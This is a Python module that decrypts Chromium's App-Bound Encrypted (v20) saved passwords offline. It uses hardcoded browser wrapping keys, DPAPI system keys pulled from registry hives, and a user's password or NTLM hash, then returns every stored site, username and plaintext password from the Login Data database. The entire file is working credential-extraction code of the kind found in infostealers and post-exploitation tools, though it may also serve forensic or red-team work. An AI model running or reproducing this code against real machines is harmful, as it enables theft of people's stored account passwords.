import os
import json
import base64
import uuid
import sqlite3
import struct
import io
from Cryptodome.Cipher import AES
from cryptography.hazmat.primitives.ciphers.aead import AESGCM, ChaCha20Poly1305

from .dpapi_system import get_dpapi_system_keys

try:
    from impacket.dpapi import (
        MasterKeyFile, MasterKey, DPAPI_BLOB,
        deriveKeysFromUser, deriveKeysFromUserkey,
    )
    _IMPACKET_OK = True
except ImportError:
    _IMPACKET_OK = False

try:
    import Registry
    _REGISTRY_OK = True
except ImportError:
    _REGISTRY_OK = False


V20_HARDCODED = {
    1: ("aes_gcm", bytes.fromhex(
        "B31C6E241AC846728DA9C1FAC4936651CFFB944D143AB816276BCC6DA0284787")),
    2: ("chacha", bytes.fromhex(
        "E98F37D7F4E1FA433D19304DC2258042090E2D1D7EEA7670D41F738D08729660")),
}


def has_v20_key(local_state_path):
    try:
        with open(local_state_path, 'r', encoding='utf-8') as f:
            j = json.load(f)
        return 'app_bound_encrypted_key' in j.get('os_crypt', {})
    except Exception:
        return False


def _bin_to_string(g):
    return str(uuid.UUID(bytes_le=bytes(g)))


def _find_master_key(protect_dir, guid_lower):
    for root, _dirs, files in os.walk(protect_dir):
        for fn in files:
            if fn.lower() == guid_lower:
                return os.path.join(root, fn)
    return None


def _load_master_key(path, key):
    with open(path, 'rb') as f:
        data = f.read()
    mkf = MasterKeyFile(data)
    hdr = len(mkf)
    mkl = mkf['MasterKeyLen']
    if mkl == 0:
        return None
    mk = MasterKey(data[hdr:hdr + mkl])
    mk.decrypt(key)
    return mk.decryptedKey


def _parse_key_blob(blob_data):
    buffer = io.BytesIO(blob_data)
    out = {}
    header_len = struct.unpack("<I", buffer.read(4))[0]
    out["header"] = buffer.read(header_len)
    content_len = struct.unpack("<I", buffer.read(4))[0]
    out["flag"] = buffer.read(1)[0]
    if out["flag"] in (1, 2):
        out["iv"] = buffer.read(12)
        out["ciphertext"] = buffer.read(32)
        out["tag"] = buffer.read(16)
    elif out["flag"] == 3:
        out["encrypted_aes_key"] = buffer.read(32)
        out["iv"] = buffer.read(12)
        out["ciphertext"] = buffer.read(32)
        out["tag"] = buffer.read(16)
    else:
        raise ValueError(f"Unsupported flag: {out['flag']}")
    return out


def _extract_v20_aes_key(plaintext):
    if len(plaintext) >= 8:
        hl = struct.unpack("<I", plaintext[:4])[0]
        if 4 + hl + 4 <= len(plaintext):
            cl = struct.unpack("<I", plaintext[4 + hl: 8 + hl])[0]
            content = plaintext[8 + hl: 8 + hl + cl]
            if len(content) == 32:
                return content
    try:
        parsed = _parse_key_blob(plaintext)
    except Exception:
        return None
    flag = parsed["flag"]
    if flag == 3:
        return None
    iv, ct, tag = parsed["iv"], parsed["ciphertext"], parsed["tag"]
    for kind, cipher in [
        ("aes-gcm", AESGCM(V20_HARDCODED[1][1])),
        ("chacha20", ChaCha20Poly1305(V20_HARDCODED[2][1])),
    ]:
        try:
            aes_key = cipher.decrypt(iv, ct + tag, None)
            if len(aes_key) == 32:
                return aes_key
        except Exception:
            continue
    return None


def _get_dpapi_system_keys(system_hive, security_hive, log_debug=None):
    # Shared helper: uses LSASecrets(perSecretCallback=...) instead of
    # monkeypatching the private __printSecret method.
    return get_dpapi_system_keys(system_hive, security_hive, log_debug)


def _decrypt_password(ciphertext, secret_key):
    """Decrypt one v20 (App-Bound) blob, verifying its GCM tag.

    v10/v11 entries are encrypted with the legacy DPAPI key, not the ABE key,
    so they are intentionally not handled here: return None and let the caller
    skip them instead of producing garbage plaintext.
    """
    if ciphertext[:3] != b"v20":
        return None
    if len(ciphertext) < 3 + 12 + 16:
        return None
    nonce = ciphertext[3:15]
    tag = ciphertext[-16:]
    enc = ciphertext[15:-16]
    try:
        cipher = AES.new(secret_key, AES.MODE_GCM, nonce=nonce)
        return cipher.decrypt_and_verify(enc, tag).decode("utf-8", errors="replace")
    except Exception:
        return None


def _derive_candidates(sid, cred):
    """Return a list of candidate user keys derived from password or NTLM hash."""
    if cred['type'] == 'password':
        return deriveKeysFromUser(sid, cred['secret'])
    elif cred['type'] == 'hash':
        nt_hash = cred['secret']
        # NTLM hash: 32 hex chars -> 16 bytes
        if isinstance(nt_hash, str):
            nt_hash_bytes = bytes.fromhex(nt_hash)
        else:
            nt_hash_bytes = nt_hash
        return deriveKeysFromUserkey(sid, nt_hash_bytes)
    return []


def decrypt_chromium_v20(local_state_path, login_data_path,
                         system_hive, security_hive, system_protect,
                         user_protect_dirs, cred, backup_keys,
                         log_debug=None):
    def _dbg(msg):
        if log_debug:
            log_debug(msg)

    if not _IMPACKET_OK:
        return None, "impacket is not installed"
    if not _REGISTRY_OK:
        return None, "python-registry is not installed (pip install python-registry)"

    if cred is None:
        return None, "v20 requires the user's password or NTLM hash (no creds provided)"
    if cred['type'] not in ('password', 'hash'):
        return None, ("v20 requires the user's PASSWORD or NTLM hash. "
                      "Pass 'User:Password' / 'User:NTHASH' or use -creds.")

    # Early guard: do not perform DPAPI/ABE crypto if inputs are empty/missing.
    if not os.path.isfile(local_state_path):
        return None, "Local State missing"
    if not os.path.isfile(login_data_path):
        return None, "Login Data missing"
    if os.path.getsize(local_state_path) == 0:
        return None, "Local State is empty"
    if os.path.getsize(login_data_path) == 0:
        return None, "Login Data is empty"

    try:
        machine_key, user_key = _get_dpapi_system_keys(system_hive, security_hive, _dbg)
    except Exception as e:
        return None, f"Failed to get DPAPI_SYSTEM: {e}"

    with open(local_state_path, "r", encoding="utf-8") as f:
        local_state = json.load(f)
    abek_b64 = local_state.get("os_crypt", {}).get("app_bound_encrypted_key")
    if not abek_b64:
        return None, "app_bound_encrypted_key not found"
    abek = base64.b64decode(abek_b64)
    if abek[:4] != b"APPB":
        return None, f"unexpected ABE magic {abek[:4]!r}"
    outer_raw = abek[4:]

    outer = DPAPI_BLOB(outer_raw)
    sys_guid = _bin_to_string(outer["GuidMasterKey"]).lower()
    sys_mkm = _find_master_key(system_protect, sys_guid)
    if not sys_mkm:
        return None, f"SYSTEM master key {sys_guid} not found under {system_protect}"
    system_mk = _load_master_key(sys_mkm, user_key)
    if not system_mk:
        system_mk = _load_master_key(sys_mkm, machine_key)
    if not system_mk:
        return None, "Failed to decrypt SYSTEM master key"

    inner_raw = outer.decrypt(system_mk, entropy=None)
    if not inner_raw:
        return None, "Failed to decrypt outer blob"
    inner = DPAPI_BLOB(inner_raw)
    user_guid = _bin_to_string(inner["GuidMasterKey"]).lower()

    user_mkm = None
    for pdir in user_protect_dirs:
        user_mkm = _find_master_key(pdir, user_guid)
        if user_mkm:
            break
    if not user_mkm:
        return None, f"USER master key {user_guid} not found"
    sid = os.path.basename(os.path.dirname(user_mkm))

    candidates = _derive_candidates(sid, cred)
    if not candidates:
        return None, f"no key candidates for cred type {cred['type']}"

    user_mk = None
    for cand in candidates:
        try:
            user_mk = _load_master_key(user_mkm, cand)
            if user_mk:
                break
        except Exception:
            continue
    if not user_mk:
        return None, "Failed to decrypt USER master key"

    desc = inner["Description"]
    entropies = [None, desc]
    aes_payload = None
    for ent in entropies:
        try:
            aes_payload = inner.decrypt(user_mk, entropy=ent)
            if aes_payload:
                break
        except Exception:
            continue
    if not aes_payload:
        return None, "Failed to decrypt inner blob"

    v20_key = _extract_v20_aes_key(aes_payload)
    if not v20_key:
        return None, ("App-Bound key is CNG-wrapped (flag=3). "
                      "Offline decryption is impossible without the live CNG/KSP key.")

    results = []
    skipped_legacy = 0
    failed_auth = 0
    try:
        conn = sqlite3.connect(login_data_path)
        cur = conn.cursor()
        cur.execute("SELECT origin_url, username_value, password_value FROM logins")
        for url, username, blob in cur.fetchall():
            if not blob:
                continue
            blob = bytes(blob)
            if blob[:3] != b"v20":
                skipped_legacy += 1
                continue
            pwd = _decrypt_password(blob, v20_key)
            if pwd is None:
                failed_auth += 1
                continue
            results.append((url, username, pwd))
        conn.close()
    except Exception as e:
        return None, f"Failed to read Login Data: {e}"

    if skipped_legacy:
        _dbg(f"v20: skipped {skipped_legacy} non-v20 entry(ies) "
             f"(v10/v11 need the legacy DPAPI key)")
    if failed_auth:
        _dbg(f"v20: {failed_auth} entry(ies) failed GCM authentication")
    return results, None
